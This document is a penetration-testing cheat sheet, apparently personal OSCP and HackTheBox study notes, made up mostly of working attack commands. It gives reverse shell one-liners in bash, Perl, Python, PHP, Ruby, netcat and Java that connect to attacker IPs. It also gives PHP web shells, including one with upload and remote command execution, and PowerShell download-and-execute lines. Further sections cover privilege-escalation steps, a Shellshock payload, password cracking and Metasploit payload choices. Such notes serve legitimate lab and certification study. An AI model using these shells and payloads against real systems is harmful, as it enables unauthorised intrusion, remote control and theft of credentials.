## Reverse Shells

_/dev/shm/ is a good place to save these files on target machine. Stores on RAM_
* bash
```sh 
bash -i >& /dev/tcp/[attacker IP]/[attacker LPORT] 0>&1 
```
* Perl
```perl
perl -e 'use Socket;$i="10.0.0.1";$p=1234;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
```
* Python
```python
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.0.1",1234));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'
```
or a python script
```sh
#!/usr/bin/env python
import os
import sys
try:
     os.system('nc -e /bin/bash 10.10.14.19 1234')
except:
     sys.exit()
```
* PHP
```php
php -r '$sock=fsockopen("10.0.0.1",1234);exec("/bin/sh -i <&3 >&3 2>&3");'
```
* Ruby
```ruby
ruby -rsocket -e'f=TCPSocket.open("10.0.0.1",1234).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'
```
* Netcat
```sh
Linux
nc -e /bin/sh 10.0.0.1 1234
Windows - Find a way to upload nc.exe
nc.exe 192.168.100.113 4444 –e cmd.exe
```
or
```sh
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.0.0.1 1234 >/tmp/f
```
* Java
```Java
r = Runtime.getRuntime()
p = r.exec(["/bin/bash","-c","exec 5<>/dev/tcp/10.0.0.1/2002;cat <&5 | while read line; do \$line 2>&5 >&5; done"] as String[])
p.waitFor()
```

## Local Enumeration and Privilege Escalation
### Windows
* http://www.fuzzysecurity.com/tutorials/16.html
```sh
PowerUp.ps1 - Windows privesc powershell script (watch Tally video)
sc qc
netstat -ano (-b option requires admin privileges, but you can compare PIDs from netstat and tasklist. Also with this look for ports that are open that did not appear on the nmap scan) 
tasklist
net user
net localgroups
systeminfo
```
* Sysinternals
* Use accesschk to determine if you have read/write access to services (accesschk.exe /accepteula -uwcqv "Authenticated Users" *)
* Look for "secure strings" which can be converted back to plaintext with PowerShell functions (HTB "reel" video).
* System info on Windows 7 is in C:\Windows\System32\license.rtf
* System info on Windows XP is in C:\Windows\System32\eula.txt
* dir C:\"Program Files"  » Directory contents Windows Program Files folder
* Modify tokens - Use rotten potato (HTB tally)

### Linux
* Examples
** https://blog.g0tmi1k.com/2011/08/basic-linux-privilege-escalation/
* Wildcard hijacking
** https://www.hackingarticles.in/exploiting-wildcard-for-privilege-escalation/
```sh
php -v » PHP version
python -V » Python version
perl -v » Perl version
ls /usr/bin » contents of /usr/bin
uname -a » System information on Linux
uname -m » Architecture - Is it 64 bit or 32 bit?
ps aux » See what services are running as root
ps -ef » See what services are running as root
systeminfo » System info on Windows
id » Current user Linux
whoami » Current user Windows
pwd » Print Working Directory
```
* LinEnum script
* Look for world writable scripts, directories, chron jobs, SUID files you can modify,
* Try to modify etc/shadow or etc/sudoers
* Good sudo commands
```sh
sudo -l » All the sudo commands the current user can run 
sudo su - » Switch user to root
sudo vi » open any file as root
sudo nano » open any file as root
sudo nmap --interactive » Opens nmap in interactive mode and then type !sh to drop to root shell
```
* Check motd PAM - Verify PAM version with dpkg -l
* Escape rbash (must have ssh credentials first)
```sh
ssh [user]@[ip] -t bash --noprofile
```
__Search for SUID and SGID__
* find / -perm -g=s -type f 2>/dev/null    # SGID (chmod 2000) - run as the group, not the user who started it.
* find / -perm -u=s -type f 2>/dev/null    # SUID (chmod 4000) - run as the owner, not the user who started it.
* Don't forget you can also run commands with the "find" binary, so if that has SUID bit set it is vulnerable
* When exploiting SUID, use /bin/sh. /bin/bash will strip SUID.

__Scripts to find world writable directories/files__ 
* World writable directories:
```sh
find / \( -wholename '/home/homedir*' -prune \) -o \( -type d -perm -0002 \) -exec ls -ld '{}' ';' 2>/dev/null | grep -v root
```
* World writable directories for root:
```sh
find / \( -wholename ‘/home/homedir*’ -prune \) -o \( -type d -perm -0002 \) -exec ls -ld ‘{}’ ‘;’ 2>/dev/null | grep root
```
* Find world writable files in /etc:
```sh
find /etc -perm -2 -type f 2>/dev/null
```
* And the following command searches for world writable directories:
```sh
find / -writable -type d 2>/dev/null
```

## Spawning TTY Shell
```sh
python -c 'import pty; pty.spawn("/bin/sh")'
stty raw -echo
export TERM=xterm
```
```sh
echo os.system('/bin/bash')
```
```sh
/bin/sh -i  
```
* perl
```sh
perl -e 'exec "/bin/sh";'
```
```sh
exec "/bin/sh";
```
* ruby
```sh
exec "/bin/sh"
```
* lua
```sh
os.execute('/bin/sh')
```
* From within nmap -> !sh
* From within vi -> :!bash

## PHP Web Shell
```php
<?php echo shell_exec($_GET['cmd']); ?>
```
```php
<?php
$output = shell_exec('nc.exe 10.11.0.97 443 -e cmd.exe');
echo "<pre>$output</pre>";
?>
```
```php
# Windows version, can be used by referencing $phpCode variable
# File upload
$phpCode = <<< 'EOD'
<?php
if (isset($_REQUEST['fupload'])) {
   file_put_contents($_REQUEST['fupload'], file_get_contents("http://10.10.14.15:8000/" . $_REQUEST['fupload']));
};
# RCE
if (isset($_REQUEST['fexec'])) {
   echo "<pre>" . shell_exec($_REQUEST['fexec']) . "</pre>";
};
?>
EOD;
```

* Other shell resources
 * pentest monkey
 * python-pty-shells

## SMB (ports 135, 139, 445)
* enum4linux [target host] » Enumeration
* nmap -vv -Pn --script smb-vuln* [target ip] » returns known vulnerabilities with system
* Search metasploit for scripts for those vulnerabilities
* Add payloads » use show payloads in metasploit, reverse tcp shell is most reliable
* Connect with smbclient (need to escape \\)
* smbclient \\\\[ip]\\folder (usually share)
* Fingerprint SMB with smbclient -L [ip]


## smtp (Port 25)
* During enumeration, look for Hello: 
|     220 Mail Service ready
|     EHLO Invalid domain address.
to verify it is behaving like an smtp server
* View commands and syntax http://www.samlogic.net/articles/smtp-commands-reference.htm


##MSSQL (port 1433)
* nmap scripts - Enumerate and run commands. I.e. https://nmap.org/nsedoc/scripts/ms-sql-xp-cmdshell.html
* xp_cmdshell - powerful extended procedure used to run the command line from MSSQL
* mssqlclient.py - Python script to connect to MSSQL remotely

## MySQL (port 3306)
* Authentication Bypass - https://www.exploit-db.com/exploits/19092
* If MySQL is running as root, you can execute system commands from a MySQL shell.


## Tools MISC

*nc* - TCP swiss army knife. Check verions, openbsd does not support -e, thus you can't send a command

*gobuster* - as go to directory enumeration

*BurpSuite* - Burp Suite tricks: Watch ippsec popcorn

*nmap* - to run vulnerability scan, "nmap --script vuln [ip]"

*exiftool* - Read and write meta information in files

*msfvenom* - 
 * To understand flags: https://github.com/rapid7/metasploit-framework/wiki/How-to-use-msfvenom 
 * also look at https://netsec.ws/?p=331 for examples
 * When using netcat, need Inline reverse shell (/shell_reverse_tcp as opposed to the stager /shell/reverse_tcp)

*ps1encode.rb* - similar to msfvenom, use with eternalblue

*cadaver* - Command-line WebDAV client for linux

*thunderbird* - Mozzila email client

*enum4linux* - smb enumeration script

*smbclient* - ftp like smb client

*ftp* - connect to ftp server. Can be in ASCII mode or binary mode. binary mode good for uploading binaries

*mount* - Mount an smb share (Ex from HTP Tally: mount -t cifs -o username=Finance //10.10.10.59/ACCT /mnt/smb)

*mssqlclient.py* - script to remotely connect to MSSQL server 

*sqsh* - Connect to MSSQl server. Options are -S host:port -U username -P password. Can turn on xp_cmdshell (watch HTP Tally)

*sqlmap* - Test a site for SQL injection vulnerabilities. Recommended to capture a POST or GET request and let sqlmap parse it for you https://sneakerhax.com/tool-tips-sqlmap-with-post-requests/

*nishang* - folder for powershell reverse shell scripts. (HTP tally and other videos)

*cewl* - Create a word list from a webpage

*netdiscover* - an active/passive arp reconnaissance tool

## Infiltration/Exfiltration
* wget
* Windows powershell version of wget ex:
IEX(New-Object Net.WebClient).downloadString('http://10.10.14.15:8000/PowerUp.ps1')
   * If you are in cmd.exe, or using xp_cmdshell, you need to type "powershell" first and put the whole command in quotes( SQL> xp_cmdshell "powershell IEX(New-Object Net.WebClient).DownloadString('http://10.10.14.15:8000/PowerUp.ps1')"
* curl - piping curl output to bash will allow you to execute file without downloading. Can also upload files to webserver
* base64 encode file, copy contents, then paste where needed
* See if tftp or ftp are running and connect with them
* Write your own files (bind shells or reverse shells)


## CMS Exploitation/Info 
```sh
nikto -h [target ip][optional: port] » Default is port 80
```
* Make sure to examine the source code of the CMS in order to determine where passwords are stored.

* Joomla, Wordpress, and other web dev apps often hold credentials in plain text in php files such as configuration.php

* Drupal
   * Default files: CHANGELOG.txt
   * droopescan
* Wordpress
   Default files:
   * wp-config.php
   * wp-admin (DIR)
   * wpscan
* Microsoft IIS
  * Hosted files stored in c:\Inetpub\wwwroot
  * use cadaver to check for WebDav
  * Typically runs .asp and .aspx files
  * Upload .asp or .aspx reverse shell. If filtering for .asp uploads, try: (< IIS 6.0)
```sh
cadaver <target>
dav:/> put shell.asp.txt
dav:/> copy shell.asp.txt shell.asp;.txt # alternative to `copy` is `move`
```
  * Sharepoint has its own wordlists under /usr/share/seclists/Web-Content. A good site layout default page is /_layouts/viewlsts.aspx 
  
* Webmin
  * not really a CMS, but it is a web based interface for Unix system administration
  * port 10000
  * Webmin < 1.290 / Usermin < 1.220 - Arbitrary File Disclosure (Perl)
     * https://www.exploit-db.com/exploits/2017
* ColdFusion
  * Created by Adobe, it has evolved from a CMS to its own scripting language
  * Based on java (so it can run java scripts)
  * LFI at https://www.exploit-db.com/exploits/14641
  * Can set scheduled tasks to upload files from your own server. (HTP Arctic, OSCP MIKE)
  * Files typically listed under /CFIDE and /cfdocs (/CFIDE/administrator)
  * Seclists has its own ColdFusion directory fuzz list

## Password Cracking
* John the ripper
```sh
john -h
ex.
john hash_file --wordlist=/usr/share/wordlists/rockyou.txt
```
* hydra
```sh
hydra -l [username] -P [wordlist file] -s [port, if not standard] [ip] server service
```

## Metasploit search tips
* "search help"
* Can use keywords. Ex: "search type:exploits"
* search the metasploit db for exploits. Can be narrowed down to the specific system you are trying to compromise. After an exploit is chosen, choose the appropriate payload. The best option is to establish a reverse shell. If using an exploit not on Metasploit, you need to set up a multi handler to listen for the response (metasploit automatically does this) Order of recommended payloads is:
  * windows/meterpreter/reverse_tcp
  * java/meterpreter/reverse_tcp
  * php/meterpreter/reverse_tcp
  * php/meterpreter_reverse_tcp
  * ruby/shell_reverse_tcp
  * cmd/unix/interact
  * cmd/unix/reverse
  * cmd/unix/reverse_perl
  * cmd/unix/reverse_netcat_gaping
  * windows/meterpreter/reverse_nonx_tcp
  * windows/meterpreter/reverse_ord_tcp
  * windows/shell/reverse_tcp
  * generic/shell_reverse_tcp  
* There are 4 categories of programs to choose from:
  * Auxilary: Good for scanning (probably correct)
  * Exploits: Specific exploits for systems
  * Payloads: Payload attached to exploit
  * Post: Programs to use after establishing shell

## Exploit-db
* searchploit » Show options
* searchsploit -u » update database
* searchploit [term]


## Meterpreter
* type "shell" to drop to native shell

## nmap  
- used for host discovery on local network
```sh
nmap -sC -sV -oA nmap [target host] » IPPsec preferred flags for scanning
nmap  -sn [ip network/CIDR] » Host discovery ping scan
nmap -sT [target host] » TCP connect scan
nmap -sS [target host] » TCP SYN scan
nmap -sU [target host] » UDP port scan
nmap -sV [target IP address] » port scan with service detection
nmap -sV -O [target IP address] » port scan with service and OS detection
nmap -A [target IP address] » aggressive scan
nmap -p 1-100 [target host] » scanning port ranges
nmap -sU -sS -p U:137-139,T:137-139,445 [target host] 
nmap --script=[scriptname] [target host] » executes scripts
nmap -vv -Pn --script [key words] [target ip] - scans target for vulnerabilities based on key words
```
## Exploits/Bugs/Vulns
__Buffer Overflows__
* Watch Cyber Mentor videos
* Create unique pattern /usr/share/metasploit-framework/tools/exploit/pattern_create.rb -l [bytes]
* Once you have fuzzed the application with the pattern, copy the value of EIP. Paste it in the following script:
/usr/share/metasploit-framework/tools/exploit/pattern_offset.rb -l [bytes] -q [EIP value - I.E. 386F4337]
* List of all possible chars in exploit (badchars fuzzing): https://bulbsecurity.com/finding-bad-characters-with-immunity-debugger-and-mona-py/
* Find modules and dlls that have "jmp esp" with !mona modules - (make sure this address is written in little endian in the payload)


__ShellShock__
* () { :; }; /bin/bash
* Sometimes output is not shown, good way to check for vulnerability is using the sleep command and measuring response time
* Make sure to redirect stderr to stdout (2>&1) in order to see error messages
* Apache servers need a blank "echo" before the command in order for it to read properly
* https://blog.cloudflare.com/inside-shellshock/
* versions of Bash prior to September 2014. Can enumerate when box was patched through Apache or distro versions
* Exploits vulnerable Bash shell through http request
* Helps to find a hosted bash script, can enumerate through gobuster. Often in /cgi-bin/
* nmap -sV -p80 --script http-shellshock --script-args uri=/cgi-bin/,cmd=ls "target" (No great, only works when webserver prints output, may need to edit the script, check out ippsec shocker video)

__Dirty Cow__
* https://dirtycow.ninja
* Linux 2.x.x -> 4.x.x
* Example usage at ippsec Valentine video (https://www.youtube.com/watch?v=XYXNvemgJUo)
* When using the exploit, give it around 30 seconds to run and then enter ctrl+c, it looks like it hangs but it has already changed the root password.

__Heartbleed__
* Older versions of Ubuntu and Apache servers are vulnerable
* can check with nmap --script vuln [ip] or ssylyze --heartbleed [ip]
* Usable exploit "heartbleed.py" at https://gist.github.com/eelsivart/10174134

## Windows MISC

* Windows powershell version of wget ex >> echo IEX(New-Object Net.WebClient).DownloadString('http://10.10.14.15:8000/PowerUp.ps1')
* Full command to download and run file >> echo IEX(New-Object Net.WebClient).DownloadString('http://10.10.14.15:8000/PowerUp.ps1') | powershell -noprofile -

## Linux MISC

* Linux uses "magic bytes", which are the first few bytes in a file, to determine the file type. Useful for changing the mime type
* Linux file system explained https://www.thegeekstuff.com/2010/09/linux-file-system-structure/

## TTPs
* Enumerate all ports, udp and tcp
* Search for exploits on all ports from most familiar to least familiar (or low to high number)
* run vulnerability scripts against all ports
* If you have access to some file server, check permission on every file, see if you can upload or download
* For windows, check every smb share for permissions. See if you can upload nc.exe
* Once on the system, go through local priv esc steps
* Once you have a cmd.exe shell on Windows, try to get a powershell shell. You can then run PowerUp.ps1
* For webservers, check /cgi-bin/, gobuster doesn't always get it
* Attempt to reuse passwords


This guy has a good blog
https://blog.propriacausa.de/wp-content/uploads/2016/07/oscp_notes.html